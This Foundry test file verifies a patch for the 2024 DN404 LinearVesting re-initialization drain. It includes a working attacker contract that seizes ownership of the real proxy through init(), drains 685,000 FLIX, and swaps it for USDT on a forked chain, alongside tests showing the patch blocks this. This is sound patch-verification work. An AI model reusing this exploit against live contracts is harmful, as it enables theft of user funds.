// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the DN404 / LinearVesting re-init drain (Feb 2024).
//
// The fix (patch/fix.diff): LinearVesting.init() starts with
// `require(owner == address(0), "already initialized")`, so it can only run while the
// proxy has no owner. The patched runtime in patch/runtime/<address>.hex is the patched
// source compiled with the on-chain contract's exact settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode. The proxy delegatecalls into that implementation address.
//
// Run: _shared/run_poc.sh 2024-02-DN404_exp --match-path test/DN404_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface ILinearVesting {
    function init(IERC20Min initToken, uint256 initPeriods, uint256 initInterval) external;
    function withdraw(IERC20Min otherToken, uint256 amount, address receiver) external;
    function setHandler(address newHandler) external;
    function owner() external view returns (address);
    function handler() external view returns (address);
    function token() external view returns (address);
    function periods() external view returns (uint256);
    function interval() external view returns (uint256);
}

interface IUniPairV3 {
    function swap(address recipient, bool zeroForOne, int256 amountSpecified, uint160 sqrtPriceLimitX96, bytes calldata data)
        external
        returns (int256 amount0, int256 amount1);
}

address constant VICTIM = 0x2c7112245Fc4af701EBf90399264a7e89205Dad4; // TransparentUpgradeableProxy
address constant IMPL = 0xe58aCB560FC33e283ab70c700A0F2eed0E333e0a; // LinearVesting implementation
address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant FLIX = 0x83Cb9449b7077947a13Bf32025A8eAA3Fb1D8A5e;
address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
address constant UNIV3_PAIR = 0xa7434b755852F2555D6F96B9E28bAfE92F08Df97;

/// The attack from test/DN404_exp.sol::testExploit (the Playground's DN404Drain), moved into
/// its own contract so it can run against both versions.
contract DN404Attacker {
    function attack() external {
        uint256 amount = IERC20Min(FLIX).balanceOf(VICTIM);
        ILinearVesting(VICTIM).init(IERC20Min(WETH), 1, 1_000_000_000_000_000_000);
        ILinearVesting(VICTIM).withdraw(IERC20Min(FLIX), amount, address(this));
        IUniPairV3(UNIV3_PAIR).swap(address(this), true, int256(amount), 4_295_128_740, "");
    }

    function uniswapV3SwapCallback(int256 amount0Delta, int256, bytes memory) external {
        IERC20Min(FLIX).transfer(msg.sender, uint256(amount0Delta));
    }
}

contract DN404PatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xe58acb560fc33e283ab70c700a0f2eed0e333e0a.hex";
    ILinearVesting constant VESTING = ILinearVesting(VICTIM);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_196_685);
        vm.label(VICTIM, "LinearVesting Proxy");
        vm.label(IMPL, "LinearVesting");
        vm.label(FLIX, "FLIX");
        vm.label(USDT, "USDT");
        vm.label(UNIV3_PAIR, "FLIX/USDT V3 Pair");
    }

    function _applyPatch() internal {
        vm.etch(IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attacker becomes owner, drains 685,000 FLIX and
    /// sells it for ~169,577.74 USDT.
    function test_vulnerable_reinitDrainsVesting() public {
        uint256 flixBefore = IERC20Min(FLIX).balanceOf(VICTIM);
        DN404Attacker attacker = new DN404Attacker();
        attacker.attack();
        uint256 usdt = IERC20Min(USDT).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: proxy FLIX before", flixBefore, 18);
        emit log_named_decimal_uint("vulnerable: proxy FLIX after", IERC20Min(FLIX).balanceOf(VICTIM), 18);
        emit log_named_decimal_uint("vulnerable: attacker USDT", usdt, 6);
        assertEq(VESTING.owner(), address(attacker), "attacker seized owner");
        assertEq(IERC20Min(FLIX).balanceOf(VICTIM), 0, "vesting reserve drained");
        assertGt(usdt, 169_000e6, "attacker realized ~169.5K USDT");
    }

    /// Patched: the same attack reverts at init(); owner, config and the FLIX reserve are untouched.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        address ownerBefore = VESTING.owner();
        address tokenBefore = VESTING.token();
        uint256 periodsBefore = VESTING.periods();
        uint256 intervalBefore = VESTING.interval();
        uint256 flixBefore = IERC20Min(FLIX).balanceOf(VICTIM);

        DN404Attacker attacker = new DN404Attacker();
        vm.expectRevert(bytes("already initialized"));
        attacker.attack();

        emit log_named_address("patched: owner after attack", VESTING.owner());
        emit log_named_decimal_uint("patched: proxy FLIX after attack", IERC20Min(FLIX).balanceOf(VICTIM), 18);
        emit log_named_decimal_uint("patched: attacker USDT", IERC20Min(USDT).balanceOf(address(attacker)), 6);
        assertEq(VESTING.owner(), ownerBefore, "owner unchanged");
        assertEq(VESTING.token(), tokenBefore, "token unchanged");
        assertEq(VESTING.periods(), periodsBefore, "periods unchanged");
        assertEq(VESTING.interval(), intervalBefore, "interval unchanged");
        assertEq(IERC20Min(FLIX).balanceOf(VICTIM), flixBefore, "vesting reserve intact");
        assertEq(flixBefore, 685_000e18);
        assertEq(IERC20Min(USDT).balanceOf(address(attacker)), 0, "no USDT for the attacker");

        // Without the ownership takeover, withdraw() stays owner-only.
        vm.prank(address(attacker));
        vm.expectRevert(bytes("Ownable: caller is not the owner"));
        VESTING.withdraw(IERC20Min(FLIX), flixBefore, address(attacker));
    }

    /// Patched: a fresh, uninitialized LinearVesting can still be initialized once, by its
    /// deployer; a second init() from anyone else reverts.
    function test_patched_firstInitStillWorksOnce() public {
        _applyPatch();
        address fresh = makeAddr("freshVestingProxy");
        vm.etch(fresh, IMPL.code); // patched runtime, empty storage
        ILinearVesting v = ILinearVesting(fresh);
        address deployer = makeAddr("deployer");
        address attacker = makeAddr("attacker");

        vm.prank(deployer);
        v.init(IERC20Min(FLIX), 10, 604_800);
        assertEq(v.owner(), deployer, "first init sets the owner");
        assertEq(v.token(), FLIX);
        assertEq(v.periods(), 10);
        assertEq(v.interval(), 604_800);

        vm.prank(attacker);
        vm.expectRevert(bytes("already initialized"));
        v.init(IERC20Min(WETH), 1, 1e18);
        assertEq(v.owner(), deployer, "owner unchanged after the second init");
    }

    /// Patched: the real owner keeps its powers on the live proxy (setHandler, withdraw).
    function test_patched_ownerFunctionsStillWork() public {
        _applyPatch();
        address realOwner = VESTING.owner();
        address newHandler = makeAddr("handler");
        address treasury = makeAddr("treasury");

        vm.prank(realOwner);
        VESTING.setHandler(newHandler);
        assertEq(VESTING.handler(), newHandler, "owner can set the handler");

        vm.prank(realOwner);
        VESTING.withdraw(IERC20Min(FLIX), 1_000e18, treasury);
        assertEq(IERC20Min(FLIX).balanceOf(treasury), 1_000e18, "owner can withdraw");
        assertEq(IERC20Min(FLIX).balanceOf(VICTIM), 684_000e18);
    }
}
